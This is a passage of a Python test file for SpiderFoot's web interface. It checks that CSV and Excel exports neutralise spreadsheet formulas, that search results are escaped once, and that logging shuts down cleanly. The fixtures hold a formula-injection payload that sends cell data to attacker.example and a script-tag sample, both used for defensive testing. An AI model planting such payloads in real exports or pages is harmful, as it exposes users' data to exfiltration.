        self.assertEqual(captured[0]['__modules__']['sfp_fake']['opts']['api_key'], 'KEY-<b>-0123456789')
        page = sfwebui.clonescan(scan_id)
        self.assertIn('id="module_sfp_fake"', page)
        self.assertNotIn('SHODANKEY', page)

    # ------------------------------------------------------------------
    # CSV exports: spreadsheet formulas from scan data stay text

    FORMULAS = {
        '=HYPERLINK("https://attacker.example/?"&A1,"Click")': '\'=HYPERLINK("https://attacker.example/?"&A1,"Click")',
        '+1+1': "'+1+1",
        '-2+3': "'-2+3",
        '@SUM(A1:A9)': "'@SUM(A1:A9)",
        '\tTAB': "'\tTAB",
        '\rCR': "'\rCR",
        '-5': '-5',
        '+3.25': '+3.25',
        '-1.5e3': '-1.5e3',
        '- 5': "'- 5",
        'www.example.com': 'www.example.com',
        'a=b': 'a=b',
    }

    def test_csv_cell_neutralises_formulas_and_keeps_plain_numbers(self):
        for value, expected in self.FORMULAS.items():
            with self.subTest(value=value):
                self.assertEqual(csv_cell(value), expected)
        for value in (0, 1, -5, None, 2.5):
            self.assertEqual(csv_cell(value), value)

    def _csv_rows(self, data):
        return list(csv.reader(io.StringIO(data.decode('utf-8'), newline='')))

    def test_every_csv_export_neutralises_formulas(self):
        """Regression: the xlsx exports kept formulas as text, the CSV ones wrote them raw."""
        values = list(self.FORMULAS)
        scan_id, hashes = self._scan("=1+1", "example.com", [("INTERNET_NAME", value) for value in values])
        dbh = SpiderFootDb(self.default_options)
        dbh.correlationResultCreate(scan_id, "=rule", "=rule name", "=descr", "HIGH", "=yaml", "@title", hashes[:1])
        for value in values:
            dbh.scanLogEvent(scan_id, "INFO", value, "@component")
        sfwebui = self._webui()

        def cells(data):
            return [cell for row in self._csv_rows(data)[1:] for cell in row]

        exports = {
            'scaneventresultexport': sfwebui.scaneventresultexport(scan_id, "INTERNET_NAME", "csv"),
            'scaneventresultexportmulti': sfwebui.scaneventresultexportmulti(scan_id, "csv"),
            'scansearchresultexport': sfwebui.scansearchresultexport(scan_id, "INTERNET_NAME", None, "csv"),
            'scanexportlogs': sfwebui.scanexportlogs(scan_id),
        }
        for name, data in exports.items():
            with self.subTest(export=name):
                found = cells(data)
                for expected in self.FORMULAS.values():
                    self.assertIn(expected, found)
                for cell in found:
                    if cell[:1] in ('=', '+', '-', '@', '\t', '\r'):
                        self.assertRegex(cell, r'^[+-]\d')  # only plain numbers start so
        self.assertIn("'=1+1", cells(exports['scaneventresultexportmulti']))  # the scan name
        self.assertIn("'@component", cells(exports['scanexportlogs']))
        correlations = cells(sfwebui.scancorrelationsexport(scan_id, "csv"))
        for expected in ("'=rule name", "'@title", "'=descr"):
            self.assertIn(expected, correlations)
        # the excel dialect's tab-separated sibling too
        tabbed = sfwebui.scaneventresultexport(scan_id, "INTERNET_NAME", "csv", "excel-tab").decode('utf-8')
        self.assertIn("'+1+1", tabbed)

    # ------------------------------------------------------------------
    # Search results: the exports write the values as stored, /search
    # escapes them once and the UI decodes them once before setting text

    SEARCHED = ['a"b', '<b>bold</b> & co', "O'Brien <script>alert(1)</script>", 'Tom & Jerry&amp;&lt;',
                '=HYPERLINK("https://attacker.example/?"&A1,"Click")', '-5']
    SEARCH_SOURCE = 'src "q" <&> &quot;.example.com'

    def _search_scan(self):
        return self._scan("search", self.SEARCH_SOURCE, [("RAW_RIR_DATA", value) for value in self.SEARCHED])

    def test_scansearchresultexport_csv_writes_the_values_as_stored(self):
        """Regression: the export wrote searchBase()'s HTML-escaped values, so a"b came out as a&quot;b."""
        scan_id, _ = self._search_scan()
        data = self._webui().scansearchresultexport(scan_id, "RAW_RIR_DATA", None, "csv")
        rows = self._csv_rows(data)
        self.assertEqual(rows[0], ["Updated", "Type", "Module", "Source", "F/P", "Data"])
        self.assertCountEqual([row[5] for row in rows[1:]], [csv_cell(value) for value in self.SEARCHED])
        self.assertIn('a"b', [row[5] for row in rows[1:]])
        self.assertIn('\'=HYPERLINK("https://attacker.example/?"&A1,"Click")', [row[5] for row in rows[1:]])
        self.assertIn('-5', [row[5] for row in rows[1:]])
        for row in rows[1:]:
            self.assertEqual((row[1], row[2], row[3], row[4]), ("RAW_RIR_DATA", "sfp_dnsresolve", self.SEARCH_SOURCE, "0"))
        text = data.decode('utf-8')
        # no escaped form of a value (the literal entities in two of them stay as they are)
        for escaped in ("a&quot;b", "&lt;b&gt;bold", "O&#x27;Brien", "Jerry&amp;amp;", "src &quot;q&quot;", "&lt;&amp;&gt;"):
            self.assertNotIn(escaped, text)
        self.assertIn("Tom & Jerry&amp;&lt;", text)

    def test_scansearchresultexport_excel_writes_the_values_as_stored(self):
        import openpyxl
        scan_id, _ = self._search_scan()
        book = openpyxl.load_workbook(io.BytesIO(self._webui().scansearchresultexport(scan_id, "RAW_RIR_DATA", None, "excel")))
        sheet = book["RAW_RIR_DATA"]
        # Updated, Module, Source, F/P, Data (the type names the sheet)
        self.assertEqual([cell.value for cell in sheet[1]], ["Updated", "Module", "Source", "F/P", "Data"])
        cells = {row[4].value: row[4].data_type for row in sheet.iter_rows(min_row=2)}
        self.assertCountEqual(cells, self.SEARCHED)
        self.assertEqual(cells['=HYPERLINK("https://attacker.example/?"&A1,"Click")'], 's')  # text, not a formula
        self.assertEqual({row[2].value for row in sheet.iter_rows(min_row=2)}, {self.SEARCH_SOURCE})

    def test_search_answers_values_escaped_once_as_its_clients_expect(self):
        """/search keeps its shape: the UI (sf.unescape), sfcli and the MCP web backend decode it once."""
        scan_id, _ = self._search_scan()
        rows = self._webui().search(scan_id, "RAW_RIR_DATA", None)
        self.assertCountEqual([row[1] for row in rows], [html.escape(value) for value in self.SEARCHED])
        for row in rows:
            self.assertEqual(row[2], html.escape(self.SEARCH_SOURCE))
            self.assertNotIn("<", row[1] + row[2])
        self.assertCountEqual([unescape_html(row[1]) for row in rows], self.SEARCHED)
        self.assertEqual({unescape_html(row[2]) for row in rows}, {self.SEARCH_SOURCE})

    def test_the_ui_renders_search_results_as_text_decoded_once(self):
        """The scan page decodes /search's escaping with sf.unescape, then sets text: no markup, no &quot;."""
        import ast
        import os
        import re
        js_dir = os.path.join(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))),
                              "spiderfoot", "static", "js")
        with open(os.path.join(js_dir, "spiderfoot.js"), encoding="utf-8") as f:
            core = f.read()
        with open(os.path.join(js_dir, "spiderfoot.scaninfo.js"), encoding="utf-8") as f:
            scaninfo = f.read()

        # sf.unescape, run here as the browser runs it: one pass over the five entities html.escape writes
        entities = ast.literal_eval(re.search(r"const ENTITIES = (\{[^}]*\});", core).group(1))
        pattern = re.search(r"sf\.unescape = \(text\) => String\(text \?\? \"\"\)\.replace\(/([^/]+)/g, \(m\) => ENTITIES\[m\]\);",
                            core).group(1)

        def sf_unescape(text):
            return re.sub(pattern, lambda m: entities[m.group(0)], text)

        decode = re.search(r"const decodeSearch = \(row\) => \(\{(.*?)\}\);", scaninfo, re.S).group(1)
        self.assertIn("data: sf.unescape(row[1])", decode)
        self.assertIn("source: sf.unescape(row[2])", decode)
        self.assertIn("(await sf.search(id, query, type)).map(decodeSearch)", scaninfo)

        scan_id, _ = self._search_scan()
        rows = self._webui().search(scan_id, "RAW_RIR_DATA", None)
        self.assertCountEqual([sf_unescape(row[1]) for row in rows], self.SEARCHED)  # not a&quot;b, not a"b twice decoded
        self.assertEqual({sf_unescape(row[2]) for row in rows}, {self.SEARCH_SOURCE})
        self.assertIn("Tom & Jerry&amp;&lt;", [sf_unescape(row[1]) for row in rows])

        # and the decoded text only ever reaches the page as text (textContent, text nodes)
        for name in sorted(os.listdir(js_dir)):
            if name.endswith(".js"):
                with open(os.path.join(js_dir, name), encoding="utf-8") as f:
                    code = f.read()
                with self.subTest(script=name):
                    self.assertIsNone(re.search(r"\.(innerHTML|outerHTML)\b|insertAdjacentHTML|document\.write|"
                                                r"createContextualFragment|srcdoc", code))
        self.assertIn('else if (key === "text") node.textContent = String(value);', core)
        self.assertIn("node.append(child instanceof Node ? child : document.createTextNode(String(child)));", core)

    # ------------------------------------------------------------------
    # close(): no log listener, handler or queue is left behind

    def test_close_stops_the_log_listener_and_detaches_the_handler(self):
        before = len(_monitor_threads())
        spiderfoot_logger = logging.getLogger("spiderfoot")
        handlers_before = list(spiderfoot_logger.handlers)
        sfwebui = self._webui()
        self.assertEqual(len(_monitor_threads()), before + 1)
        listener = sfwebui._logListener
        self.assertIsNotNone(listener)
        sfwebui.close()
        self.assertEqual(len(_monitor_threads()), before)
        self.assertIsNone(listener._thread)
        self.assertEqual(spiderfoot_logger.handlers, handlers_before)
        sfwebui.close()  # twice is fine

    def test_close_returns_when_records_are_logged_while_it_stops_the_listener(self):
        """close() used to stop the listener before detaching the handler: records logged in
        between went on a queue nobody read, and once they filled its pipe, join_thread() hung."""
        import sfwebui as module
        # this instance must attach the queue handler itself (an earlier test may have left one)
        spiderfoot_logger = logging.getLogger("spiderfoot")
        for handler in list(spiderfoot_logger.handlers):
            spiderfoot_logger.removeHandler(handler)
            self.addCleanup(spiderfoot_logger.addHandler, handler)
        sfwebui = self._webui()
        self.assertIsNotNone(sfwebui._logHandler)
        real_stop = module.stop_listener

        def stop_then_log(listener):
            real_stop(listener)
            noisy = logging.getLogger("spiderfoot.test_close")
            for n in range(400):
                noisy.debug("x" * 1000 + str(n))

        closer = threading.Thread(target=sfwebui.close, daemon=True)
        with mock.patch.object(module, 'stop_listener', stop_then_log):
            closer.start()
            closer.join(timeout=20)
        self.assertFalse(closer.is_alive(), "close() is stuck in join_thread()")

    def test_close_leaves_a_queue_it_was_given_alone(self):
        import queue
        given = queue.Queue()
        opts = self.default_options
        opts['__modules__'] = dict()
        before = len(_monitor_threads())
        sfwebui = SpiderFootWebUi(self.web_default_options, opts, given)
        self.assertIsNone(sfwebui._logListener)
        self.assertEqual(len(_monitor_threads()), before)
        sfwebui.close()
        given.put("still usable")
        self.assertEqual(given.get_nowait(), "still usable")

    def test_close_on_an_instance_whose_init_raised(self):
        with self.assertRaises(TypeError):
            SpiderFootWebUi(None, {'x': 1})
        SpiderFootWebUi.close(SpiderFootWebUi.__new__(SpiderFootWebUi))
